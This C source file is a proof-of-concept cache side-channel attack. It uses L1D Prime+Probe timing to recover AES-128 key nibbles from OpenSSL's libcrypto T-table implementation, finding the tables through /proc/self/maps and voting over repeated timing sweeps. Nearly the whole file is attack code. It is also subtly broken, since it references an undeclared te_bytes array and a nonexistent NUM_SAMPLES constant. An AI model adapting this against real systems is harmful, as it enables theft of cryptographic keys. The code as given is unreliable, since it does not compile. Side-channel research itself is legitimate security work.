#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <x86intrin.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sched.h>
#include <time.h>

#include <fcntl.h>
#include <sys/types.h>
#include <unistd.h>

#define AES_MAXNR 14
typedef struct { unsigned int rd_key[4 * (AES_MAXNR + 1)]; int rounds; } AES_KEY;
extern int  AES_set_encrypt_key(const unsigned char *userKey, const int bits, AES_KEY *key);
extern void AES_encrypt(const unsigned char *in, unsigned char *out, const AES_KEY *key);

#define PAGE_SIZE            4096
#define CACHE_LINE_SIZE        64
#define L1D_ASSOCIATIVITY       8
#define L1D_SETS               64
#define NUM_PAGES            2048
#define MONITOR_LINE            0
#define PASS_SAMPLES         5000

static inline int get_cache_set_index(uintptr_t addr) {
    return (addr >> 6) & (L1D_SETS - 1);
}
static inline void serialize_full(void) { _mm_mfence(); _mm_lfence(); }

static inline uint64_t probe_chase(uint8_t **set) {
    volatile uint8_t *p = set[0];
    _mm_lfence();
    uint64_t t0 = __rdtsc();
    _mm_lfence();
    for (int k = 0; k < L1D_ASSOCIATIVITY; k++) {
        p = *(volatile uint8_t **)p;
    }
    _mm_lfence();
    uint64_t t1 = __rdtsc();
    _mm_lfence();
    asm volatile ("" :: "r"(p) : "memory");
    return t1 - t0;
}

static inline void shuffle_indices(int *a, int n) {
    for (int i = n - 1; i > 0; i--) {
        int j = rand() % (i + 1);
        int t = a[i]; a[i] = a[j]; a[j] = t;
    }
}

static void build_linked_list(uint8_t **set, int *perm) {
    for (int i = 0; i < L1D_ASSOCIATIVITY; i++) {
        uint8_t *cur = set[perm[i]];
        uint8_t *nxt = set[perm[(i + 1) % L1D_ASSOCIATIVITY]];
        *(uint8_t**)cur = nxt;
    }
}

static inline void prime_chase(uint8_t **set) {
    volatile uint8_t *p = set[0];
    for (int k = 0; k < L1D_ASSOCIATIVITY; k++) {
        p = *(volatile uint8_t **)p;
    }
    asm volatile ("" :: "r"(p) : "memory");
}

static AES_KEY g_aeskey;
static inline void victim_function(const uint8_t *pt, uint8_t *ct) {
    AES_encrypt(pt, ct, &g_aeskey);
}

static const uint8_t TE_SIG[4][16] = {

    {0xa5,0x63,0x63,0xc6, 0x84,0x7c,0x7c,0xf8, 0x99,0x77,0x77,0xee, 0x8d,0x7b,0x7b,0xf6},

    {0x63,0x63,0xc6,0xa5, 0x7c,0x7c,0xf8,0x84, 0x77,0x77,0xee,0x99, 0x7b,0x7b,0xf6,0x8d},

    {0x63,0xc6,0xa5,0x63, 0x7c,0xf8,0x84,0x7c, 0x77,0xee,0x99,0x77, 0x7b,0xf6,0x8d,0x7b},

    {0xc6,0xa5,0x63,0x63, 0xf8,0x84,0x7c,0x7c, 0xee,0x99,0x77,0x77, 0xf6,0x8d,0x7b,0x7b},
};
static uint8_t *find_table(const uint8_t sig[16]) {
    FILE *f = fopen("/proc/self/maps", "r");
    if (!f) return NULL;
    char line[512];
    uint8_t *found = NULL;
    while (fgets(line, sizeof line, f)) {
        if (!strstr(line, "libcrypto")) continue;
        unsigned long start, end; char perms[8];
        if (sscanf(line, "%lx-%lx %7s", &start, &end, perms) != 3) continue;
        if (perms[0] != 'r') continue;
        uint8_t *hit = memmem((void*)start, end - start, sig, 16);
        if (hit) { found = hit; break; }
    }
    fclose(f);
    return found;
}

static int build_eviction_set(uint8_t *pool, int target_set, uint8_t **ev) {
    int ec = 0;
    for (int page = 0; page < NUM_PAGES && ec < L1D_ASSOCIATIVITY; page++) {
        uint8_t *base = pool + (size_t)page * PAGE_SIZE;
        for (int off = 0; off < PAGE_SIZE && ec < L1D_ASSOCIATIVITY; off += CACHE_LINE_SIZE) {
            uint8_t *addr = base + off;
            if (get_cache_set_index((uintptr_t)addr) == target_set)
                ev[ec++] = addr;
        }
    }
    if (ec < L1D_ASSOCIATIVITY) return 0;
    int perm[L1D_ASSOCIATIVITY];
    for (int i = 0; i < L1D_ASSOCIATIVITY; i++) perm[i] = i;
    shuffle_indices(perm, L1D_ASSOCIATIVITY);
    build_linked_list(ev, perm);
    return 1;
}

static void sweep_nibble(uint8_t **ev, int kb, const int group[4], uint64_t out[16]) {
    static const int FIXV[6] = {0x1, 0x2, 0x5, 0x8, 0xB, 0xE};
    uint8_t pt[16], ct[16];
    int gorder[16];
    for (int g = 0; g < 16; g++) out[g] = 0;
    for (int fi = 0; fi < 6; fi++) {
        int fixv = FIXV[fi];
        for (int s = 0; s < PASS_SAMPLES; s++) {
            for (int g = 0; g < 16; g++) gorder[g] = g;
            shuffle_indices(gorder, 16);
            for (int gi = 0; gi < 16; gi++) {
                int guess = gorder[gi];
                for (int j = 0; j < 16; j++) pt[j] = (uint8_t)rand();
                for (int t = 0; t < 4; t++)
                    if (group[t] != kb)
                        pt[group[t]] = (uint8_t)((fixv << 4) | (rand() & 0xF));
                pt[kb] = (uint8_t)((guess << 4) | (rand() & 0xF));
                prime_chase(ev);
                serialize_full();
                victim_function(pt, ct);
                serialize_full();
                out[guess] += probe_chase(ev);
            }
        }
    }
}

static int decide_nibble(const uint64_t sums[16]) {
    int best = 0;
    for (int g = 1; g < 16; g++) if (sums[g] < sums[best]) best = g;
    return best ^ MONITOR_LINE;
}

#define VOTES 3
static int recover_nibble_vote(uint8_t **ev, int kb, const int group[4]) {
    int tally[16] = {0}, best = 0;
    for (int v = 0; v < VOTES; v++) {
        uint64_t sums[16];
        sweep_nibble(ev, kb, group, sums);
        tally[decide_nibble(sums) & 0xF]++;
    }
    for (int g = 1; g < 16; g++) if (tally[g] > tally[best]) best = g;
    return best;
}

int main(void) {
    cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(2, &cs);
    sched_setaffinity(0, sizeof(cs), &cs);
    srand(time(NULL) ^ getpid());

    static const uint8_t KEY[16] = {
        0x2b,0x7e,0x15,0x16, 0x28,0xae,0xd2,0xa6,
        0xab,0xf7,0x15,0x88, 0x09,0xcf,0x4f,0x3c
    };
    if (AES_set_encrypt_key(KEY, 128, &g_aeskey) != 0) {
        fprintf(stderr, "AES_set_encrypt_key failed\n"); return 1;
    }

    {
        static const uint8_t k0[16] = {0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15};
        static const uint8_t pt[16] = {0x00,0x11,0x22,0x33,0x44,0x55,0x66,0x77,
                                       0x88,0x99,0xaa,0xbb,0xcc,0xdd,0xee,0xff};
        static const uint8_t exp[16]= {0x69,0xc4,0xe0,0xd8,0x6a,0x7b,0x04,0x30,
                                       0xd8,0xcd,0xb7,0x80,0x70,0xb4,0xc5,0x5a};
        AES_KEY tk; uint8_t ct[16];
        AES_set_encrypt_key(k0, 128, &tk);
        AES_encrypt(pt, ct, &tk);
        printf("AES self-test (FIPS-197): %s\n",
               memcmp(ct, exp, 16) == 0 ? "PASS" : "FAIL");
    }

    uint8_t *tbl[4];
    for (int t = 0; t < 4; t++) {
        tbl[t] = find_table(TE_SIG[t]);
        if (!tbl[t]) { fprintf(stderr, "Te%d not found in libcrypto\n", t); return 1; }
    }

    size_t pool_sz = (size_t)NUM_PAGES * PAGE_SIZE;
    uint8_t *pool = mmap(NULL, pool_sz, PROT_READ | PROT_WRITE,
                         MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (pool == MAP_FAILED) { perror("mmap"); return 1; }

    int recovered[16];
    for (int i = 0; i < 16; i++) recovered[i] = -1;

    for (int t = 0; t < 4; t++) {

        uint8_t *mon = tbl[t] + MONITOR_LINE * CACHE_LINE_SIZE;
        int tset = get_cache_set_index((uintptr_t)mon);
        uint8_t *ev[L1D_ASSOCIATIVITY];
        if (!build_eviction_set(pool, tset, ev)) {
            fprintf(stderr, "Te%d: failed to build eviction set for set %d\n", t, tset);
            continue;
        }
        printf("Te%d @ %p -> L1D set %2d   (key bytes %2d,%2d,%2d,%2d)\n",
               t, (void*)tbl[t], tset,
               te_bytes[t][0], te_bytes[t][1], te_bytes[t][2], te_bytes[t][3]);
        for (int bi = 0; bi < 4; bi++) {
            int kb = te_bytes[t][bi];
            recovered[kb] = recover_nibble_vote(ev, kb, te_bytes[t]);
        }
    }

    printf("\nbyte  recovered  actual  status\n");
    int correct = 0;
    for (int b = 0; b < 16; b++) {
        int act = KEY[b] >> 4;
        int ok = (recovered[b] == act);
        correct += ok;
        printf(" %2d      0x%X      0x%X    %s\n", b, recovered[b] & 0xF, act,
               ok ? "OK" : "FAIL");
    }

    double pct = 100.0 * (double)correct / 16.0;
    printf("\nRecovered %d / 16 upper key-nibbles correctly (= %d key bits, %.1f%% key-bit recovery).\n",
           correct, correct * 4, pct);
    printf("=> %s\n", correct >= 10
            ? "SUCCESS: AES-128 key bits recovered via L1D Prime+Probe (>=10/16)."
            : "PARTIAL: increase NUM_SAMPLES or check core pinning.");

    munmap(pool, pool_sz);
    return 0;
}
